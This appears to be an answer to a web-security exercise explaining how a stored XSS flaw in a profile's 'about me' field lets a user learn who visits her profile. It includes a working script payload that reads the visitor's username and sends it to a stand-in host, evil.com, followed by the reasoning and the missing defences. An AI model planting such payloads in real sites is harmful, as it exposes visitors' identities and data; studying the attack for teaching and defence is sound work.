

```markdown
Eve can discover the usernames of visitors by exploiting a **Stored Cross-Site Scripting (XSS)** vulnerability in the "about me" field.

### Attack Mechanism

1. **Malicious Payload Injection:** Since the platform allows raw HTML/JavaScript to be stored in the "about me" section without sanitization, Eve embeds a script tag containing the following payload:
   ```html
   <script>
     const victimUsername = document.querySelector('#username').textContent.trim();
     fetch('https://evil.com/collect?user=' + encodeURIComponent(victimUsername));
   </script>
   ```
   *(The CSS selector `#username` assumes the application assigns a predictable ID/class to the username display element. Eve can determine the exact selector by inspecting the page source or using fallback methods like parsing `document.body.innerText`.)*

2. **Execution Context & DOM Access:** When an authenticated user visits Eve's profile, the malicious script is rendered and executed within the victim's browser. Because the script is served from `friendly.com`, it executes under the same origin as the application. Under the Same-Origin Policy, scripts running on the original domain have unrestricted read access to the DOM, cookies, and session state. This allows the script to directly locate and extract the text content of the element displaying the victim's username.

3. **Data Exfiltration:** The script triggers an HTTP GET request to a server controlled by Eve (`https://evil.com/collect`). Browsers automatically execute cross-origin GET requests for `<img>`, `<script>`, and `fetch`/`XMLHttpRequest` (without preflight for simple requests), ensuring the victim's browser successfully delivers the captured username to Eve's endpoint. Eve can run a simple logging service to persist these requests.

### Privacy Violation Reasoning

The platform explicitly guarantees that *"a user cannot know who visited his profile."* This attack fundamentally violates that guarantee by shifting the data collection mechanism from the platform backend to the visiting user's own browser session. Because the script executes in the context of the logged-in visitor, it captures exactly who is viewing the profile at that moment. By monitoring logs on her external server, Eve can build a chronological list of all profile visitors, achieving a complete privacy breach.

### Security Assumptions Enabling the Attack
This exploit succeeds because:
- The application fails to implement strict output encoding or HTML sanitization for user-generated content.
- No restrictive Content Security Policy (CSP) header is present to prevent inline script execution or unauthorized external destinations.
- The platform does not obfuscate or dynamically generate the username element in a way that prevents client-side extraction.
```